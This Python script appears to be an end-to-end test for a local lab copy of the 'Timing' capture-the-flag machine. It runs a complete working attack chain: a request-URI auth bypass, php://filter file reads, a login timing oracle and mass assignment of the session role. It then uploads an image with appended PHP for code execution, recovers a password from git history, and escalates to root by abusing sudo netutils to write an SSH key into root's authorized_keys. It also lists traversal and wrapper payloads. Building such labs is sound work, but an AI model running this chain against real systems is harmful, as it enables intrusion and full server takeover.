#!/usr/bin/env python3
import base64
import email.utils
import hashlib
import http.cookiejar
import http.server
import json
import os
import re
import socketserver
import subprocess
import tempfile
import threading
import time
import urllib.parse
import urllib.request
from pathlib import Path

BASE_URL = os.environ.get("TIMING_BASE_URL", "http://127.0.0.1:18080")
SSH_HOST = os.environ.get("TIMING_SSH_HOST", "127.0.0.1")
SSH_PORT = int(os.environ.get("TIMING_SSH_PORT", "12222"))
LAB_DIR = Path(__file__).resolve().parents[1]
MANIFEST = json.loads((LAB_DIR / "flags/releases/0.1.0.json").read_text())["flags"]


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def http_get_raw(path, opener=None):
    if opener is None:
        opener = urllib.request.build_opener(NoRedirect)
    try:
        resp = opener.open(f"{BASE_URL}{path}", timeout=10)
        return resp.status, dict(resp.headers), resp.read().decode("utf-8", errors="replace")
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers), e.read().decode("utf-8", errors="replace")


def check_normal_paths():
    for path in ("/index.php", "/profile.php", "/avatar_uploader.php", "/logout.php", "/header.php"):
        status, headers, _ = http_get_raw(path)
        assert status == 302, f"{path} expected 302, got {status}"
        assert "login.php" in headers.get("Location", ""), f"{path} missing login.php redirect"

    # The original auth_check.php checks the complete request URI for login.php.
    status, _, bypass_body = http_get_raw("/profile.php?next=login.php")
    assert status == 200 and "Edit Profile" in bypass_body, "Original request-URI session check behavior changed"

    status, _, body = http_get_raw("/login.php")
    assert status == 200 and "Forgot Password?" in body
    for marker in ('id="formContent"', 'class="wrapper fadeInDown"', 'name="user"', 'name="password"', './css/login.css'):
        assert marker in body, f"Original login layout marker missing: {marker}"
    status, _, footer = http_get_raw("/footer.php")
    assert status == 200 and "Contacts" in footer and "Pricing" in footer, footer
    with urllib.request.urlopen(f"{BASE_URL}/image.php?img=images/background.jpg", timeout=10) as resp:
        assert list(resp.read(3)) == [255, 216, 255], "Original background image is missing or invalid"
    status, _, _ = http_get_raw("/css/bootstrap.min.css")
    assert status == 200
    status, _, _ = http_get_raw("/css/login.css")
    assert status == 200
    status, _, _ = http_get_raw("/js/jquery.min.js")
    assert status == 200
    status, _, _ = http_get_raw("/js/bootstrap.min.js")
    assert status == 200
    status, _, body = http_get_raw("/image.php?img=images/user-icon.png")
    assert status == 200 and len(body) > 50

    for bad in (
        "../etc/passwd",
        "/etc/passwd",
        "php://input",
        "phar://archive.phar/file",
        "zip://archive.zip#file",
        "ftp://example.invalid/file",
        "file:///etc/passwd",
        "http://example.invalid/file",
        "data://text/plain,hello",
        "expect://id",
        "https://example.invalid/file",
    ):
        status, _, body = http_get_raw(f"/image.php?img={urllib.parse.quote(bad)}")
        assert "Hacking attempt detected!" in body, f"Filter failed on {bad}"
    print("normal_paths_and_filter passed")


def check_lfi_source():
    _, _, b64 = http_get_raw("/image.php?img=php://filter/convert.base64-encode/resource=db_conn.php")
    src = base64.b64decode(b64.strip()).decode("utf-8")
    assert MANIFEST["lfi_source"] in src, f"lfi_source flag not found in db_conn.php: {src}"
    print("lfi_source passed")


def check_timing_and_login():
    t0 = time.monotonic()
    req_bad = urllib.request.Request(
        f"{BASE_URL}/login.php?login=true",
        data=urllib.parse.urlencode({"user": "nonexistent_user_xyz", "password": "x"}).encode(),
        method="POST",
    )
    with urllib.request.urlopen(req_bad, timeout=10) as r:
        r.read()
    dt_bad = time.monotonic() - t0

    t1 = time.monotonic()
    req_good = urllib.request.Request(
        f"{BASE_URL}/login.php?login=true",
        data=urllib.parse.urlencode({"user": "aaron", "password": "wrong_password"}).encode(),
        method="POST",
    )
    with urllib.request.urlopen(req_good, timeout=10) as r:
        r.read()
    dt_good = time.monotonic() - t1

    assert dt_good - dt_bad >= 0.8, f"Expected timing gap >=0.8s, got good={dt_good:.3f}s bad={dt_bad:.3f}s"

    cj = http.cookiejar.CookieJar()
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
    login_req = urllib.request.Request(
        f"{BASE_URL}/login.php?login=true",
        data=urllib.parse.urlencode({"user": "aaron", "password": "aaron"}).encode(),
        method="POST",
    )
    with opener.open(login_req, timeout=10) as resp:
        body = resp.read().decode("utf-8")
        assert "You are logged in as user" in body, body

    with opener.open(f"{BASE_URL}/profile.php", timeout=10) as resp:
        profile = resp.read().decode("utf-8")
        assert "js/profile.js" in profile and "Update" in profile, profile
        for marker in ("bootstrap snippets bootdey", "col-md-9 personal-info", "col-lg-3 control-label", "glyphicon-user"):
            assert marker in profile, f"Original profile layout marker missing: {marker}"
    print("timing_and_login passed")
    return opener


def check_mass_assignment_and_www_data(opener):
    # A normal staff session cannot access the avatar uploader.
    with opener.open(f"{BASE_URL}/avatar_uploader.php", timeout=10) as resp:
        page = resp.read().decode("utf-8", errors="replace")
        assert "Upload avatar" not in page, page

    # Mass assignment changes the current session role, not the stored user record.
    upd_req = urllib.request.Request(
        f"{BASE_URL}/profile_update.php",
        data=urllib.parse.urlencode({
            "firstName": "Aaron",
            "lastName": "Smith",
            "email": "aaron@timing.htb",
            "company": "Timing Corp",
            "role": "1",
        }).encode(),
        method="POST",
    )
    with opener.open(upd_req, timeout=10) as resp:
        data = json.loads(resp.read().decode("utf-8"))
        assert str(data["role"]) == "1", data
        assert str(data["6"]) == "1", data

    with opener.open(f"{BASE_URL}/avatar_uploader.php", timeout=10) as resp:
        page = resp.read().decode("utf-8", errors="replace")
        assert "Upload avatar" in page and 'action="upload.php"' in page, page
        assert "doUpload()" in page and "alert-uploaded-success" in page and "alert-uploaded-error" in page, page
        assert "js/avatar_uploader.js" in page, page
        js_status, _, avatar_js = http_get_raw("/js/avatar_uploader.js")
        assert js_status == 200 and "images/background.jpg" in avatar_js, avatar_js

    boundary = "----TimingE2EBoundary7MA4YWxkTrZu0gW"

    # The original uploader checks image data with getimagesize(), not just the suffix.
    invalid = b"<?php echo 'not an image'; ?>"
    invalid_body = (
        f"--{boundary}\r\n"
        'Content-Disposition: form-data; name="submit"\r\n\r\nUpload\r\n'
        f"--{boundary}\r\n"
        'Content-Disposition: form-data; name="fileToUpload"; filename="invalid.jpg"\r\n'
        "Content-Type: image/jpeg\r\n\r\n"
    ).encode() + invalid + f"\r\n--{boundary}--\r\n".encode()
    invalid_req = urllib.request.Request(
        f"{BASE_URL}/upload.php",
        data=invalid_body,
        headers={"Content-Type": f"multipart/form-data; boundary={boundary}"},
        method="POST",
    )
    with opener.open(invalid_req, timeout=10) as resp:
        invalid_text = resp.read().decode("utf-8", errors="replace")
        assert "Invalid file" in invalid_text, invalid_text

    # A real image with appended PHP mirrors the original avatar upload behavior.
    image = base64.b64decode(
        "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAIAAACQd1PeAAAADUlEQVR4nGP4z8AAAAMBAQDJ/pLvAAAAAElFTkSuQmCC"
    )
    payload = image + b"\n<?php echo 'UPLOAD_EXECUTION_OK'; ?>"
    body = (
        f"--{boundary}\r\n"
        'Content-Disposition: form-data; name="submit"\r\n\r\nUpload\r\n'
        f"--{boundary}\r\n"
        'Content-Disposition: form-data; name="fileToUpload"; filename="e2e.jpg"\r\n'
        "Content-Type: image/jpeg\r\n\r\n"
    ).encode() + payload + f"\r\n--{boundary}--\r\n".encode()

    up_req = urllib.request.Request(
        f"{BASE_URL}/upload.php",
        data=body,
        headers={"Content-Type": f"multipart/form-data; boundary={boundary}"},
        method="POST",
    )
    with opener.open(up_req, timeout=10) as resp:
        up_text = resp.read().decode("utf-8", errors="replace")
        date_hdr = resp.headers["Date"]
        assert "The file has been uploaded." in up_text, up_text

    ts = int(email.utils.parsedate_to_datetime(date_hdr).timestamp())
    found_flag = None
    for cand_ts in (ts, ts - 1, ts + 1):
        fname = hashlib.md5(f"$file_hash{cand_ts}".encode()).hexdigest() + "_e2e.jpg"
        with urllib.request.urlopen(
            f"{BASE_URL}/image.php?img=images/uploads/{fname}", timeout=10
        ) as resp:
            txt = resp.read().decode("utf-8", errors="replace")
            if "UPLOAD_EXECUTION_OK" in txt:
                found_flag = fname
                break
    assert found_flag is not None, "Uploaded image was not interpreted by PHP include"

    _, _, flag_b64 = http_get_raw(
        "/image.php?img=php://filter/convert.base64-encode/resource=/var/www/.private/www_data.flag",
        opener=opener,
    )
    flag_value = base64.b64decode(flag_b64.strip()).decode("utf-8").strip()
    assert flag_value == MANIFEST["www_data"], flag_value
    print("mass_assignment_and_www_data passed")
    return found_flag


def check_role_is_session_only():
    jar = http.cookiejar.CookieJar()
    fresh = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))
    login_req = urllib.request.Request(
        f"{BASE_URL}/login.php?login=true",
        data=urllib.parse.urlencode({"user": "aaron", "password": "aaron"}).encode(),
        method="POST",
    )
    with fresh.open(login_req, timeout=10) as resp:
        resp.read()
    with fresh.open(f"{BASE_URL}/avatar_uploader.php", timeout=10) as resp:
        page = resp.read().decode("utf-8", errors="replace")
        assert "Upload avatar" not in page, "Role was incorrectly persisted to the user record"
    print("session_only_role passed")


def check_user_and_root(opener, fname):
    # Recover the original source archive through the application's PHP filter.
    _, _, b64_zip = http_get_raw(
        "/image.php?img=php://filter/convert.base64-encode/resource=/opt/source-files-backup.zip",
        opener=opener,
    )
    zip_bytes = base64.b64decode(b64_zip.strip())
    with tempfile.TemporaryDirectory() as tmp:
        tmp_path = Path(tmp)
        zip_path = tmp_path / "backup.zip"
        zip_path.write_bytes(zip_bytes)
        subprocess.run(["unzip", "-q", str(zip_path), "-d", str(tmp_path)], check=True)
        backup_root = tmp_path / "backup"
        for required in (
            "auth_check.php",
            "admin_auth_check.php",
            "avatar_uploader.php",
            "js/profile.js",
        ):
            assert (backup_root / required).is_file(), f"Source backup missing {required}"
        git_log = subprocess.check_output(
            ["git", "-C", str(tmp_path / "backup"), "log", "-p"], text=True
        )
        m = re.search(r"-\s*\$pdo\s*=.*?'([^']+)'\s*\);", git_log)
        assert m, f"Could not find old password in git log:\n{git_log}"
        aaron_pass = m.group(1)

        # SSH as aaron to read user.txt
        ssh_base = [
            "sshpass", "-p", aaron_pass,
            "ssh", "-o", "StrictHostKeyChecking=no", "-o", "UserKnownHostsFile=/dev/null",
            "-p", str(SSH_PORT), f"aaron@{SSH_HOST}",
        ]
        user_flag = subprocess.check_output(ssh_base + ["cat /home/aaron/user.txt"], text=True).strip()
        assert user_flag == MANIFEST["user"], f"Unexpected user flag: {user_flag}"
        print("user_flag passed")

        # Generate ephemeral SSH keypair for root escalation via sudo netutils
        key_path = tmp_path / "id_ed25519"
        subprocess.run(["ssh-keygen", "-t", "ed25519", "-N", "", "-f", str(key_path)], check=True, stdout=subprocess.DEVNULL)
        pub_key = (tmp_path / "id_ed25519.pub").read_text().strip()

        serve_dir = tmp_path / "www"
        serve_dir.mkdir()
        (serve_dir / "index.html").write_text(pub_key + "\n")

        class QuietHandler(http.server.SimpleHTTPRequestHandler):
            def __init__(self, *args, **kwargs):
                super().__init__(*args, directory=str(serve_dir), **kwargs)
            def log_message(self, format, *args):
                pass

        httpd = socketserver.TCPServer(("0.0.0.0", 0), QuietHandler)
        http_port = httpd.server_address[1]
        t = threading.Thread(target=httpd.serve_forever, daemon=True)
        t.start()
        try:
            # Determine host IP reachable from container (docker0 gateway or host)
            gw_ip = subprocess.check_output(
                ssh_base + ["ip route | awk '/default/ {print $3}'"], text=True
            ).strip()
            # Use .axelrc in /home/aaron (Ubuntu 18.04 sudo preserves $HOME)
            escalate_cmd = (
                f"printf 'default_filename = /root/.ssh/authorized_keys\n' > ~/.axelrc && "
                f"printf '1\nhttp://{gw_ip}:{http_port}/\n2\n' | sudo /usr/bin/netutils >/dev/null"
            )
            subprocess.run(ssh_base + [escalate_cmd], check=True)
        finally:
            httpd.shutdown()

        root_ssh = [
            "ssh", "-i", str(key_path),
            "-o", "StrictHostKeyChecking=no", "-o", "UserKnownHostsFile=/dev/null",
            "-p", str(SSH_PORT), f"root@{SSH_HOST}",
        ]
        root_flag = subprocess.check_output(root_ssh + ["cat /root/root.txt"], text=True).strip()
        assert root_flag == MANIFEST["root"], f"Unexpected root flag: {root_flag}"
        print("root_flag passed")


def main():
    check_normal_paths()
    check_lfi_source()
    opener = check_timing_and_login()
    fname = check_mass_assignment_and_www_data(opener)
    check_role_is_session_only()
    check_user_and_root(opener, fname)
    print("ALL TIMING E2E CHECKS PASSED")


if __name__ == "__main__":
    main()
